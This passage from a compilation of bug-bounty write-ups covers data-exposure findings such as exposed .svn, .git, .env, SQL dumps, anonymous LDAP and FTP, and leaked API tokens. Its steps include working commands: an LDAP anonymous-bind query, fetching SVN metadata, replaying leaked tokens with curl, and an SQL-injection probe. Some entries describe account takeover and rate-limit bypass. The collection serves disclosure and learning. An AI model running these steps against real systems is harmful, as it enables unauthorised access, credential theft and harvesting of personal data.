4. Inside it are `tables.sql` and `tables_static.sql`; download and read them: schema plus sensitive static data.
5. Report the directory listing + exposed SQL dumps.
Root cause: The TYPO3 `typo3conf/ext/` directory is browsable and ships the extension's SQL dump files, exposing schema and static data to anyone who lists it.

> Source: https://mehedishakeel.medium.com/information-exposure-my-fourth-finding-on-hackerone-4fc4461920c4

---

## Email account enumeration in the password-reset response ($250)

**Target:** Private HackerOne program (redacted)

**Severity/Bounty:** USD 250

1. Request a password reset and capture the response; it differs depending on whether the email exists (different message/status/length).
2. Confirm by sending a known-nonexistent address and a known-existing one and diffing the responses.
3. Generate candidate addresses: collect employee names (LinkedIn/company site) and run NameToMail to expand each name into 70+ patterns (`charlie@`, `charlie.brown@`, `c.brown@`, `charlie_b@`, ...).
4. Submit the list one request at a time (respect rate limits) and flag addresses whose response matches the "exists" case.
5. Report the enumeration oracle ($250); fix is a single generic response for all addresses.
Root cause: The reset endpoint returns a distinct response for registered vs unregistered addresses, giving a reliable existence oracle that can be automated with name-based email permutations.

> Source: https://medium.com/@snoopy101/250-for-email-account-enumeration-using-nametomail-tool-cce02a17ade8

---

## Unhandled Google API error dumped a backend service token with admin scopes

**Target:** SaaS program (redacted)

**Severity/Bounty:** Not stated

1. Call the API without an Authorization header: the 401 body includes a Node.js `stack` with file paths and function names (`/usr/src/app/lib/services/userService.js`).
2. Fuzz inputs to provoke more crashes; a malformed email (`x@y.com"+OR+1=1--`) passes backend validation and is forwarded to Google's Admin SDK.
3. Google returns 400, and the application dumps the whole axios error - including `config.url` and the request headers with the backend's bearer token.
4. The token is not the user's: it is a service token for internal calls, with `admin.directory.user.security` and other scopes.
5. Validate it against Google's tokeninfo endpoint and use it to read users/groups in the domain (or at least prove the scopes).
6. Report the error-handling leak and the over-scoped backend token.
Root cause: The API returns raw exception objects (including outbound request config and headers) to the client, exposing an internal service-account token with administrative scopes.

> Source: https://medium.com/@aa.pietruczuk/improper-error-handling-leads-to-exposing-internal-tokens-3355d6b43a32

---

## LDAP anonymous bind on port 389 exposed the internal directory across three DHS domains (P3)

**Target:** US DHS program (xyz.dhs.gov and two more domains)

**Severity/Bounty:** P3 (bounty not stated)

1. Port-scan the in-scope host with a known/common-port set; port 389 (LDAP) is open alongside the web ports.
2. LDAP on a public host often allows anonymous bind. Verify with a base-scoped search:
   `ldapsearch -h <target-ip> -p 389 -x -s base -b '' \"(objectClass=*)\" \"*\" +`
3. Or use Nmap's safe scripts: `nmap -n -sV -script \"ldap* and not brute\" xyz.dhs.gov`.
4. The anonymous bind returns the directory tree - internal users, groups and other information - without credentials.
5. Repeat across the program's domains: the same misconfiguration was present on three different DHS hosts (three separate P3 reports).
6. Report each host with the ldapsearch output (redacted) and recommend disabling anonymous bind.
Root cause: The LDAP service accepts anonymous (unauthenticated) binds and answers directory queries, exposing internal user and group data to anyone who can reach port 389.

> Source: https://tamimhasan404.medium.com/ldap-anonymous-login-story-of-my-3-simple-p3-findings-d5b4a991b345

---

## Aadhaar portal exposed its full source via /.svn/wc.db and reconstructable pristine files

**Target:** resident.uidai.gov.in (Aadhaar, Government of India)

**Severity/Bounty:** Not stated (critical)

1. While browsing the target, look for VCS leftovers. The DotGit browser extension flags `.git`/`.svn` on pages as you visit them.
2. Request the Subversion metadata database directly: `wget https://resident.uidai.gov.in/.svn/wc.db`.
3. Open `wc.db` in sqlitebrowser - it holds the working-copy state: `NODES` (paths, revisions, checksums), `ACTUAL_NODE`, `REPOSITORY`.
4. In `NODES`, read the `local_relpath` column to enumerate every file path in the working copy, including files not linked from the site.
5. Fetch the pristine blobs from `.svn/pristine/<first-2-hex>/<sha1>.svn-base` using the `checksum` values in `NODES` - these are the original source files, uncompressed.
6. Rebuild the application source locally and mine it for credentials, API keys, internal endpoints and logic flaws.
7. Report the exposure; `.svn`/`.git` on production is a critical source-disclosure.
Root cause: The production web root ships the Subversion administrative directory, so `wc.db` plus the pristine store lets anyone reconstruct the complete server-side source code.

> Source: https://0xlittlespidy.medium.com/indias-aadhar-card-source-code-disclosure-via-exposed-svn-wc-db-c05519ea7761

---

## Anonymous FTP on a test subdomain exposed employees.txt with credentials (critical)

**Target:** Private program - test subdomain, port 21

**Severity/Bounty:** Not stated (critical)

1. During subdomain/port reconnaissance, note port 21 open on a test environment host.
2. Attempt an anonymous login - `ftp <host>` then user `anonymous`, any password, or `curl ftp://<host>/`.
3. The server accepts the anonymous session and lists the document root.
4. Download the interesting files: an `employees.txt` (or similar) containing staff names and plaintext credentials, plus other internal documents.
5. Verify the credentials are live only against in-scope systems (do not spray third-party services), then report.
6. Rated critical because the leaked credentials give access to internal systems.
Root cause: The FTP service allows anonymous read access to a directory that holds plaintext employee credentials and internal documents.

> Source: https://medium.com/@adhaamsayed3/ftp-access-with-anonymous-login-credentials-enabled-30e6c1877eab

---

## From an exposed error_log (P4) to full company API takeover (P1) via a leaked Authorization token

**Target:** Wildcard program (*.aex-target.com) - upload/encoding platform

**Severity/Bounty:** P4 escalated to P1

1. Enumerate subdomains (findomain/subfinder/amass), merge and dedupe into one list, filter live hosts with httpx.
2. Directory-fuzz every live host. One subdomain serves its logs: `https://aex-target.com/log.txt` (also try `error_log`, `debug.log`, `laravel.log`).
3. The log contains full HTTP request headers from past errors - including `Authorization: Token 66d3337f...` and a custom `singularityheader: appId=...`.
4. Grep the log for `/api/` to collect endpoints, e.g. `https://xxxUpload.com/api/encodingjobs/179788/`, which returns `{"detail":"Authentication credentials were not provided."}` - the endpoint exists and only needs auth.
5. Replay the leaked token: `curl https://xxxUpload.com/api/encodingjobs/ -H "Authorization: Token 66d3..."` - full job listing.
6. Fuzz the API further with an API wordlist to find `groups`, `devices`, ... endpoints, all authorised by the same token.
7. Escalate to impact: change the leaked user's email via the API, then trigger a password reset to take over the account (P1) and perform unauthorised actions across the API.
Root cause: Verbose application logging writes full request headers (including bearer tokens) to a web-served log file, and a single leaked long-lived API token authorises the whole platform API.

> Source: https://medium.com/@mohanad.hussam23/from-error-log-file-p4-to-company-account-takeover-p1-and-unauthorized-actions-on-api-35e45e43273a

---

## Oracle labs backup archive exposed as <subdomain>.zip with the site's SQL files

**Target:** labs.oracle.com (Oracle, Hall of Fame)

**Severity/Bounty:** Not stated (Hall of Fame)

1. Enumerate: `subfinder -d oracle.com -o domain.txt` then `cat domain.txt | httpx > active.txt`.
2. For every live subdomain, try backup archive names built from the subdomain itself: `labs.oracle.com/lab.zip`.
3. It returned the whole site archive - inside were `.sql` files with schema and data.
4. Generalise the naming: `<sub>.zip`, `<name>.zip`, `<sub>.<name>.zip`; extensions `.zip .7z .tar .gz .bz2 .xz .rar`; and developer favourites `sourcecode.zip`, `website_source.zip`, `website_backup.zip`, `source.zip`, `backup.zip`, `code.zip`, `website-files.zip`, `src-code.zip`.
5. Automate the wordlist with Burp Intruder or nuclei, one request per candidate.
6. Report the archive URL and a redacted sample of the SQL; Oracle patched it the next day and credited the researcher.
Root cause: A source-code backup archive was left in the web root with a guessable name derived from the hostname, exposing database dumps.

> Source: https://medium.com/@Parag_Bagul/how-i-identified-and-reported-vulnerabilities-in-oracle-and-the-rewards-of-responsible-43ee5fea457f

---

## Exposed .env on a staging subdomain handed over Mailgun credentials and a production database of many companies

**Target:** Indonesian fast-food chain site (redacted) - staging subdomain .env

**Severity/Bounty:** Not stated (paid)

1. Subdomain-enumerate the apex (subfinder via suip.biz works fine), then open each subdomain one by one - the interesting ones are dev/staging hosts.
2. One subdomain serves its config: browse `/env`, `/.env`, `/.env.local`, `/.env.prod` directly. The file came back with the full environment block.
3. Extract every credential in it: DB host/user/password, Mailgun API key, SMTP, AWS keys.
4. Validate without abuse: use the Mailgun key with `curl -s --user 'api:<key>' https://api.mailgun.net/v3/domains` - a 200 listing proves the key is live. Do the same for the DB with a single `SELECT 1`.
5. Connect to the DB and check what it holds: production tables with employee names, national ID numbers, phone numbers and addresses - and several schemas belonging to other companies (the dev was a software house).
6. Stop reading beyond proof: take a redacted sample (few rows) as evidence, do not exfiltrate the dataset.
7. Report by email; the host was shut down and the credentials rotated within four days.
Root cause: A staging host serves its `.env` file from the web root, exposing live third-party API keys and database credentials, and the database user has read access across every customer schema.

> Source: https://aminudin.medium.com/sensitive-data-exposure-take-over-all-environment-fe27b405e159

---

## Google Gerrit `chrome-internal` leaked name and email of every account that ever logged in

**Target:** Google Gerrit code review (googlesource.com, chrome-internal project)

**Severity/Bounty:** Not stated (triaged as abuse risk, then fixed)

1. Enumerate the googlesource subdomains/projects and open the internal-sounding one (`chrome-internal`) - the UI renders but hides content by role.
2. The content is empty, but the search bar is not: query it and watch the response in Burp.
3. The search API returns a JSON array of accounts with `_account_id`, `name`, `email` and avatar URLs - including `@google.com` addresses.
4. Confirm the data is real by searching for a term that returns your own account.
5. Test the "working as intended" claim: per Gerrit's documentation the search returns users who contributed or commented on changes - log in with a fresh account, make no contribution at all, and search for it.
6. Your brand-new account is returned too, so the endpoint leaks every account that ever authenticated, not just contributors.
7. Report the gap between documented behaviour and observed behaviour; it is the evidence that turns "working as intended" into a valid finding.
Root cause: The Gerrit account-search endpoint returns the full account list (name + email) to any authenticated user, including accounts that never contributed, contradicting the documented contributor-only behaviour.

> Source: https://medium.com/@lukeberner/information-disclosure-to-gdpr-breach-a-google-tale-f9e99fd5d648

---

## Third-party storefront's forgot-password page returned the account's password in plaintext

**Target:** Third-party e-commerce platform (NetData/NetKommerce) used by many companies

**Severity/Bounty:** Not stated (reported to the vendor and to the employer's security team)

1. This one is found by simply walking a vendor's storefront as a normal user: open the index, click through to the login page.
2. Note the URL shape - the app keeps a session id in the path (`.../Logon.d2w/report?<session>`), and drops you to a blank page without it.
3. Click "Forget your ID/Password?", which loads `.../ForgetPasswordv2.d2w/input?<session>`.
4. Enter a few random letters in the password field and submit "Email My User ID/New Password".
5. The next page errors ("Please try again"), so click the retry link - the new path re-issues the request with the submitted value.
6. The response emails the account's **existing password in plaintext** (the database stores it unhashed), i.e. the reset flow discloses the credential instead of issuing a new one.
7. Confirm on your own account, then check whether the vendor's other customer sites run the same code (Google-dork the distinctive path `ForgetPassword.d2w`) - they did, so one flaw affects every client of the platform.
8. Report to the vendor and to the affected company's security team; do not test other clients' live accounts.
Root cause: The forgot-password handler emails the stored password instead of a reset token, and the password is stored unhashed, so the reset flow discloses working credentials in plaintext.

> Source: https://medium.com/@jacvbtaylor/how-i-discovered-a-password-vulnerability-4da2d5e48e88

---

## Nokia HOF in five minutes: GitHub dorks found a public repo with the production DB username and password

**Target:** Nokia (responsible disclosure / HOF)

**Severity/Bounty:** Hall of Fame

1. Find the organisation's GitHub presence manually - `website.tld github` in a search engine, then open the org page. Do not rely on automated GitHub secret scanners alone; they miss context.
2. Walk the org's repositories and search code with the classic dork list (techgaun/github-dorks): `password`, `secret`, `token`, `filename:.env`, `"jdbc:"`, `"mysql://"`, connection strings, `DB_PASSWORD`.
3. Read the hits in context - a file holding the database username and password was committed publicly.
4. Validate without touching production: check whether the host in the connection string resolves to a Nokia-owned asset and whether the credentials are still live (one benign `SELECT 1`/login attempt at most).
5. Report via the responsible-disclosure channel with the repo URL, file path, commit and the credential type - never paste the full secret into a public report.
6. The vendor replied within three hours.
7. Note the dork that paid off, but remember: this lane is only run when the program allows GitHub/OSINT discovery.
Root cause: A production database credential was committed to a public repository of the organisation, exposing the username and password to anyone who searches the org's code with basic dorks.

> Source: https://sl4x0.medium.com/how-i-got-into-nokia-hof-in-5-mins-99ce16583bd4

---

## Government recruitment portal: an open /wcd_official directory exposed 5,000 applicants' PII, and access.php accepted admin:admin

**Target:** Indian government department recruitment portal (target.gov.in)

**Severity/Bounty:** Critical (reported to NCIIPC)

1. Subdomain recon (crt.sh, subfinder, amass, assetfinder) lands on `target.gov.in`; directory-brute force it.
2. Find `/wcd_official/` - it lists applicant files with names, contact details and application data for more than 5,000 people.
3. Keep fuzzing inside that path and find `access.php` - the department's online recruitment admin panel.
4. Log in with `admin:admin`: add users, accept or reject applications, view every applicant, generate bulk admit cards and check application status.
5. Stop immediately (real applicants' PII) and report to the national CERT (NCIIPC) with a redacted sample.
6. Root causes: directory listing on the upload path plus default credentials on the admin panel; both need fixing before the data is indexed.
Root cause: The recruitment portal shipped an openly listable upload directory and an admin panel that still used the default administrator credentials.

> Source: https://medium.com/@narangrhythm8/how-i-hacked-admin-panel-of-one-of-the-indian-department-online-recruitment-portal-ce8438ffb5f7

---

## An unauthenticated id/birthday lookup leaked full user records, and the rate limit was bypassed with X-Forwarded-Host

**Target:** Company identity lookup API (bug bounty, identity protected)

**Severity/Bounty:** Critical (mass PII disclosure)

1. Find the endpoint `GET /id/<13-digit-id>?birthday=dd-mm-yyyy`; it answers unauthenticated with the record: id, first name, last name, date of birth and other personal data.
2. Probe the error handling - an unknown id answers "We don't know this ID", while a known id with a wrong birthday answers "The birthday we have for this ID does not match the one you provided". That difference is a working oracle for both parts.
3. Brute-forcing the id: after about five attempts the rate limiter kicks in and the endpoint stops answering for 30-60 minutes.
4. Bypass the limiter by adding an `X-Forwarded-Host` header (Burp Battering Ram / Turbo Intruder with a rotating header value) - the limiter keys on the source host, not on the forwarded one, and requests flow again.
5. With valid ids in hand, brute-force the birthday: the format is `dd-mm-yyyy`, so generate a date list with a short Python script over the plausible age range and let the oracle confirm each guess.
6. The volume returned is the impact: names and birth dates for the entire customer base, fetched without a single authentication.
7. Report with the oracle evidence and the header-based limiter bypass; note that the endpoint needs both an unguessable id and an ownership check, and that the limiter must key on the real client.
Root cause: The lookup endpoint authenticated nobody, returned distinguishable errors that revealed whether an id and a date of birth were valid, and its rate limiter trusted a client-supplied forwarding header.

> Source: https://cristivlad.medium.com/unauthenticated-massive-pii-leak-d182ad3f7553

---

## The forgot-password response of a large courier business returned the username, the password and the security answer

**Target:** Chilexpress (Chile) business accounts

**Severity/Bounty:** Critical (credential disclosure, full account takeover)

1. Open a business account and notice the odd login behaviour: the first time, the account is created as a fixed name (`User01`) keyed by the company's RUT, and on later logins the RUT alone resolves the account and shows that name.
2. Put Burp in front of the "Forgot Password" flow and read the response of the POST: it returns the full user record - username, password, secret question and the answer to it.
3. Log in with the credentials from that response to prove the impact (the author verified access and the ability to place post-payment purchases, without completing any purchase).
4. Do not place orders or spend the account; a successful login plus the leaked fields is a sufficient proof.
5. Report to the company with the request/response pair; the response of a password-reset endpoint must never contain credentials.
6. Takeaway: read the bodies of reset/lookup responses for every account-type flow you touch - business and RUT-based logins are often built by a different team and leak what the consumer flow does not.
Root cause: The forgot-password endpoint returned the account's username, plaintext password and security answer in its response body, so anyone who knew the RUT could take the account over.

> Source: https://medium.com/hacking-info-sec/password-reset-token-disclosure-chilexpress-88b53f963851

---

## The classroom lookup returned every member's api_key, oauth_token and password_reset_token

**Target:** Educational platform (BugSwagger engagement)

**Severity/Bounty:** Critical (account takeover of every classroom member)

1. The application lets teachers create classrooms and share them with students; each classroom has a join code.
2. Fetch the classroom with the code: `GET /v1/.../search?classroom_code={code}` - and read what comes back. Besides the classroom it contains the full user records of everybody in it: `email`, `salt_password`, `password_digest`, `api_key`, `oauth_token`, `password_reset_token`.
3. The code is public (it is the code you share with a class), so the endpoint is effectively unauthenticated - anyone with a code gets every member's tokens.
4. Take a token that has business value: with a member's e-mail and their leaked `password_reset_token`, start a password reset, then complete it with the leaked token and set a new password.
5. Verify on your own account in a classroom you created before touching anybody else's, then report with the response excerpt (redacted) and the request.
6. The rule: a list endpoint must never serialise the whole user record - select the fields the view needs, and never return secrets (api keys, oauth tokens, reset tokens, digests) to the client.
Root cause: A classroom search endpoint returned the complete user records of every member, including API keys, OAuth tokens and password-reset tokens, which turned a public join code into mass account takeover.

> Source: https://uchihamrx.medium.com/edu-hack-how-a-simple-request-compromised-entire-classrooms-users-7cefc1225654

---

## Three info disclosures from one recon pass (AWS key via SQLi response, dev PII in JS, internal API key)

**Target:** Brazilian program (subdomain.example.com.br)

**Severity/Bounty:** 2 Medium + 1 Low (all accepted)

1. Recon surfaced a fontawesome-webfont .svg?v= URL that returned an XML 'Access Denied' response.
2. Intercept in Burp and fuzz payloads: SSTI {{4*4}} triggers a 500; the SQLi probe +ORDER+BY+1 makes the app return an XML containing the company's AWSAccessKeyId (no SecretKey, so severity lowered).
3. Enumerate the app's JavaScript files; one (https://app.example.com/<hash>.js) embeds developer PII (CPF, phone number, full name) as JSON inside the code.
4. JS from another scope area holds an internal API key passed via GET URL, though most of its functions had decent access control.
5. Report all three - accepted.

Root cause: Verbose permission/error responses leaking cloud credentials, and sensitive data hardcoded in client-served JavaScript.

> Source: https://medium.com/@jm7.zx/3-information-disclosure-in-bug-bounty-program-e0c12f6e25d5

---

## Exposed dev subdomain running a Laravel debugger (logs, source paths, versions)

**Target:** dev.ABC.ZYX (well-known company)

**Severity/Bounty:** $140 (of $318.39 assessed)

1. Run subdomain enumeration (e.g. Sublist3r); notice dev.ABC.ZYX.
2. The dev subdomain exposes a Laravel debugging tool: it shows the framework version (PHP/Laravel 7.4.33), full request logs (dates, methods, IP addresses, URLs), and lets you delete logged requests.
3. Browsing https://dev.ABC.ZYX/home reveals full application details: server-side paths of PHP files, their contents, and all application frames.
4. Report as security misconfiguration / sensitive information exposure.

Root cause: A development environment with the Laravel debugger enabled is internet-reachable on a dev subdomain, leaking logs, source paths and framework versions.

> Source: https://cyberbh.medium.com/how-i-found-my-first-318-39-bugs-10ccd2379320

---

## NASA employee PII in an indexed .txt report found via Google dork

**Target:** nasa.gov (Bugcrowd)

**Severity/Bounty:** duplicate / informational

1. Run the Google dork site:nasa.gov inurl:.txt and scroll the results.
2. A .txt file hosted on a sub-subdomain of nasa.gov contains an activity report including employee PII: names, phone numbers, email addresses, fax numbers and postal addresses.
3. Report with PoC and steps on Bugcrowd - closed as duplicate and triaged informational.

Root cause: An internal activity report containing employee PII was published as a plain .txt file and indexed by search engines.

> Source: https://interc3pt3r.medium.com/stargazing-risks-exploring-the-data-breach-that-exposed-nasa-employees-pii-68692cf7a5e9

---

## Microsoft - two chained IDORs let advertisers identify individual consumers who visited their ads (PUID/ANID chain)

**Target:** Microsoft (Outlook / ads ecosystem)

**Severity/Bounty:** fixed February 2024

1. While browsing Outlook, spot an API in Burp history that returns a hash-like string; the same value appears in the ANON cookie as ANON=A=<value>&E=...&W=1.
2. Changing the query parameter the API accepts returns other users' values (IDOR #1) - but the value alone contains no PII, so impact must be proven.
3. Research the value: per Microsoft's privacy statement it is a per-user advertising identifier shared with advertisers to prove real visitors clicked their ads (sales rep confirmed new advertisers can see these values).
4. The ad-facing parameter is not email but "puid"; find a second endpoint in Burp history that accepts an email value in a header and returns that PUID (IDOR #2).
5. Chain: enumerate emails -> PUIDs via IDOR #2; as an advertiser, convert PUIDs to ANIDs which end up in the ANON cookies of consumers who visit your ads - identifying individual consumers (and their emails) who viewed/clicked ads.

Root cause: Two independent IDORs (value-by-query-parameter and PUID-by-email-header) expose Microsoft's advertising identifier, enabling advertiser-side de-anonymization of ad viewers.

> Source: https://medium.com/@avig2009/advertisers-able-to-identify-individual-consumers-who-visited-their-ads-microsoft-bug-bounty-a8bcb2d727f2

---

## Passive customer-data disclosure via AlienVault OTX associated URLs - invoices and customer emails without touching the target

**Target:** two private bug bounty programs (target.com)

**Severity/Bounty:** 500 EUR + 400 USD

1. Open https://otx.alienvault.com/indicator/domain/target.com and check the 'Associated URLs' section - URLs historically observed for the domain.
2. Customer invoices (50+) and customer email addresses (400+ across two programs, big-MNC customers) were indexed there from the targets' own invoice/download links.
3. If the web UI shows no results, use the API: https://otx.alienvault.com/api/v1/indicators/domain/target.com/url_list?limit=100&page=1 (or GAU, which fetches OTX among its sources).
4. Download the leaked artifacts as proof and report - purely passive recon, zero requests to the target.

Root cause: The targets' customer-facing invoice/records URLs (containing sensitive data) were crawled and archived by OTX, disclosing customer PII to anyone querying the domain indicator.

> Source: https://v3d.medium.com/information-disclosure-story-of-500-400-bounty-97d3b343f9ad

---

## Docker Hub passive recon - public org images decompile to production DB credentials and SSH keys

**Target:** gcashsupport/* public Docker Hub images (Globe GCash)

**Severity/Bounty:** -> (purely passive, no target interaction)

1. Search Docker Hub for the company name (e.g. 'gcash') - 43 results owned by the legitimate org account.
2. Pick the most interesting image (gcashsupport/ms-login - the login gateway service); review tags and image layers: the production database is an Amazon RDS instance.
3. Pull and run locally: docker run -d gcashsupport/ms-login:1.0 - inspect ENV (only DB_HOST visible, no creds).
4. List the container files: login.jar (~39MB, the only non-default file) - the Spring Boot application.
5. Copy the jar out of the container and decompile with JD-GUI: src/main/resources/application.properties contains the database credentials.
6. Repeat across the org's other public images - all expose configured databases, and some contain SSH keys granting server login.
7. The whole attack is passive (no requests to the target's infrastructure) - nothing triggers their monitoring.

Root cause: Production database credentials and SSH keys are baked into publicly pullable Docker Hub images owned by the organization.

> Source: https://ph-hitachi.medium.com/how-i-hacked-globe-gcash-services-and-manage-to-get-access-on-multiple-databases-including-ssh-9ca781348e8f

---

## 403-differential-guided fuzzing - keyword-sensitive forbidden subdomains hide an exposed beta dashboard

**Target:** beta.redacted.com (employees PII dashboard)

**Severity/Bounty:** out of scope (UAT/pre-release) - appreciation letter

1. Enumerate subdomains and fuzz them with dirsearch; most findings are dead ends (2 days of login pages with nothing).
2. Re-triage the screenshots collecting 403/401 subdomains that are KEYWORD-SENSITIVE: e.g. admin.redacted.com/admin returns 403/401 but admin.redacted.com/man returns 404 - a differential that indicates a hidden real path behind the forbidden response.
3. Run dirsearch again against only those keyword-sensitive subdomains.
4. A 200 appears: https://beta.redacted.com/form/dashboard - a fully functional dashboard allowing add/delete/update actions on employee records (PII).
5. Lesson: read the policy first - the finding was on a testing/UAT pre-release environment and was ruled out of scope; only an appreciation letter was issued.

Root cause: A pre-release dashboard is deployed internet-accessible with no authentication, discoverable by fuzzing paths behind keyword-differential 403/401 responses rather than treating all forbidden subdomains as dead.

> Source: https://medium.com/@the.bugcrowd.testerpawan/how-i-disclosed-employees-pii-the-mistake-i-made-ca299a155440

---

## admin.zip backup exposure found by content discovery - website backup with admin and DB credentials

**Target:** LG (one of their domains, public disclosure approved)

**Severity/Bounty:** -> (triaged quickly)

1. Map the target's attack surface first so fuzzing can focus on specific vulnerabilities.
2. Run content discovery (ffuf) with a strong custom wordlist - Jason Haddix's content_discovery_all.txt (https://gist.github.com/jhaddix/b80ea67d85c13206125806f0828f4d10) contains the tricky filenames that generic lists miss.
3. On one LG domain the wordlist surfaces /admin.zip - a full website backup standing in the webroot.
4. The archive contains all config files and sensitive content including admin and database credentials.
5. Report: quickly triaged by a responsive security team; public disclosure approved.
6. Lesson: exposed backups are usually found by wordlist quality, not tool choice - maintain a personal wordlist that grows with experience.

Root cause: A complete website backup (admin.zip) with credentials was left in the publicly served webroot, discoverable by standard content discovery with a comprehensive wordlist.

> Source: https://medium.com/@rubixrub/how-i-could-have-hacked-one-lg-website-with-a-simple-recon-8306e6e4be54

---

## Exposed .git directory - goop dump leaks Zendesk credentials and the admin panel

**Target:** uat1-middleware.<target> (BugSwagger pentest engagement)

**Severity/Bounty:** -> (Zendesk panel takeover)

1. Fingerprint the target for source-control exposure: /.git/ present on the middleware host.
2. Dump the entire repository with goop: goop https://uat1-middleware.<target>/ (reconstructs the git objects from the exposed .git directory).
3. Review the recovered source: configuration files contain the Zendesk panel credentials used by the admin.
4. Log into the Zendesk panel with the leaked credentials - full admin support-panel access (tickets, user data).
5. Chain pattern: exposed .git -> full source -> hardcoded third-party SaaS credentials -> administrative panel takeover.

Root cause: A deployable .git directory was left in the webroot, exposing the source code including hardcoded Zendesk admin credentials.

> Source: https://sl4x0.medium.com/how-a-git-file-leads-to-zendesk-panel-takeover-11e8d2812076

---

## Retention-claim mismatch - the 'stored 24 hours then deleted' promise is never enforced ($200)

**Target:** itdeaddrop.example.com (encrypted dead-drop messaging, HackerOne)

**Severity/Bounty:** $200 (low)

1. Read the product's security claims: 'Your encrypted message is stored for 24 hours, then deleted' - a concrete, testable retention promise.
2. Create a dead-drop message; record the access link and its creation timestamp.
3. Re-access the link AFTER the 24-hour window (25h, then days later) - the message is still served: the claimed deletion never runs.
4. Impact framing: recipients skip deleting shared links/passwords because they trust the stated TTL; if the messenger account or device is later compromised, all 'expired' links are still readable - the false promise defeats the users' own hygiene.
5. First submission was rejected; a clear report with attack scenario and impact timeline got it accepted as low severity with $200.
6. Technique: enumerate every quantified security claim (TTLs, deletion, retention, encryption guarantees) and verify each mechanically - claims without enforcement are findings.

Root cause: The advertised 24-hour message retention limit is not enforced server-side; messages persist indefinitely while users rely on the stated TTL for their own cleanup decisions.

> Source: https://harish45.medium.com/i-found-a-simple-but-rare-misconfiguration-and-got-200-on-a-hackerone-program-5863b6c51538

---

## The forgotten storage collection - iterable photo IDs with no token leak chat-shared assets ($1,500)

**Target:** program.com (undisclosed)

**Severity/Bounty:** $1,500

1. Notice an interesting photo URL format: https://program.com/photos/111/222.jpg - two red flags: the image IDs look iterable and there is no token/key protecting the asset.
2. Iterate the IDs: the data belongs to a feature that should definitely not be public (user-shared content such as chat attachments).
3. Check the sibling collections: several similar collections exist and all of them ARE protected - one was left behind, and it stores all the images from the service.
4. Report: immediately confirmed and fixed; $1,500 bounty.
5. Lessons encoded by the finder: iterated IDs in storage give zero protection when the gate is forgotten; public and sensitive asset storages must be separated; private images should require login or a token; monitoring should flag mass iteration.

Root cause: One storage collection among several was deployed without the access protection its siblings enforce, exposing user-shared images behind guessable sequential IDs.

> Source: https://medium.com/@aa.pietruczuk/1500-bounty-how-unprotected-directory-leaked-sensitive-info-929b55515232

---

## Backup SQL dump on a government host - users.sql beside phpinfo and Apache manuals (NCIIPC)

**Target:** target.gov.in (Indian government, NCIIPC RVDP)

**Severity/Bounty:** -> (reported to NCIIPC)

1. Run directory/file discovery on the enumerated government hosts: dirsearch -u https://target.gov.in -x 404,403.
2. Notable hits: /info.php and /pi.php (both PHPInfo()), /manual/index.html (Apache server documentation), and /users.sql.
3. Browse each manually: the PHPInfo pages expose full server configuration; the Apache manual confirms the stack.
4. Open /users.sql - a database backup dump containing user_name, user_district, user_office_code, user_mobile_number, user_password, user_email for regular users AND the administrator.
5. Report the full set to the NCIIPC team.
6. Technique: always include flat FILE names (users.sql, db.sql, backup.sql, dump.sql, info.php, pi.php, phpinfo.php, test.php) in directory scans - backup dumps left in the web root are a recurring government/legacy-host finding.

Root cause: A raw database backup file (users.sql) and PHPInfo pages persist in the web root of a government server, disclosing all users' PII and password data without authentication.

> Source: https://medium.com/@p.ra.dee.p_0xx01/how-i-found-pii-disclosure-of-users-phpinfo-page-nciipc-rvdp-58bec4ba27da

---

## Recursive .DS_Store mining - one exposed file cascades into the whole directory tree

**Target:** AWS-hosted URLs in a private Bugcrowd program

**Severity/Bounty:** -> (paid; full path enumeration)

1. Read the program's focus areas first (cross-customer access, RCE, malicious uploads, authN/authZ, SAML...) and align the hunt.
2. Discover an exposed .DS_Store file on the target's AWS-hosted URLs - it contains 100 directory/file entries.
3. Parse it with gehaxelt/Python-dsstore (python3 main.py .DS_Store) - yields the directory names (and files: dated PDFs, internal docs).
4. RECURSE: every directory listed may contain its own .DS_Store - script the sweep with HEAD requests (status 200 = another .DS_Store) and parse each newly found file again.
5. Each layer reveals more directories and files; the cascade enumerates the storage structure far beyond the original leak.
6. Technique: .DS_Store exposure is not a single-file bug - treat it as a graph: parse -> probe each entry for another .DS_Store -> repeat until closure; the tree walk multiplies the finding's value.

Root cause: macOS .DS_Store files persist in the web roots of S3/CloudFront-hosted deployments, and their recursive presence maps the entire directory structure.

> Source: https://medium.com/@akrachliy/interesting-ds-store-finding-worth-6ee7cc46458d

---

## NASA odd subdomain - manual link traversal into a full Perl source leak

**Target:** subdomain.nasa.gov (docs/site/showdoc)

**Severity/Bounty:** -> (NASA Hall of Fame; initially disputed OOS)

1. Recon by dork: intext:register site:*.nasa.gov - collect subdomains with registration flows (hunting for XSS).
2. Visit each subdomain slowly; one ODD subdomain (never seen in 31 days of hunting) hosts an admin page.
3. Probe the parameterized URL https://subdomain.nasa.gov/docs/site/showdoc?mnemonic=NEWS_LETTER with a single quote - an error appears (SQLi not exploitable, but the instinct says there is more).
4. Manually visit EVERY link posted on the site (manual fuzzing, no tools) - one page leaks the entire internal PERL source code.
5. The leaked code contains admin login details; initially marked out-of-scope/duplicate-adjacent by triage, ultimately accepted into the Hall of Fame.
6. Technique: (1) dork for register/signup pages to shortlist live code paths; (2) an error-prone parameter on an odd subdomain is a marker for more - crawl the site's own links BY HAND; legacy CGI/Perl corners of large orgs leak full source when an entry point errors.

Root cause: A legacy Perl/CGI page on an unmaintained NASA subdomain dumps its full source code including administrative authentication details.

> Source: https://medium.com/@Ajakcybersecurity/how-i-got-hall-of-fame-in-nasa-4d098c413f9e

---

## Unknown-vendor tokens in JS - the Wistia apiPass tools never flag

**Target:** victim.com (private HackerOne program)

**Severity/Bounty:** medium triage / high bounty

1. Inspect the site's JavaScript manually (Burp, on a _nuxt/*.js bundle) - find a token in an unfamiliar format: wistiaApiPass:"11a99c****".
2. Note WHY tools missed it: secret scanners match predefined patterns (AWS/Google/Slack keys) - an unknown vendor's token format is invisible to them; manual JS review is the only reliable net.
3. Research the vendor: Wistia is a video hosting/marketing platform - read its API documentation to learn the token's capabilities.
4. Validate the token against the documented API: it works and allows reading victim.com's projects, uploading new projects, and deleting existing ones.
5. Prove impact safely: upload a TEST project to victim.com's Wistia account, verify it appears, then delete it - demonstrates full account control without destroying real data.
6. Report - triaged medium, paid at high.
7. Technique: (1) any unrecognized credential-shaped string in client JS gets a vendor lookup + API-docs check - the impact statement comes straight from the docs (read/upload/delete); (2) PoC discipline for token leaks: create-and-delete a test object, never touch existing data; (3) do not treat a clean secret-scanner run as 'no secrets' - obscure SaaS tokens (Wistia, Mixpanel, Intercom-class) are pattern-invisible.
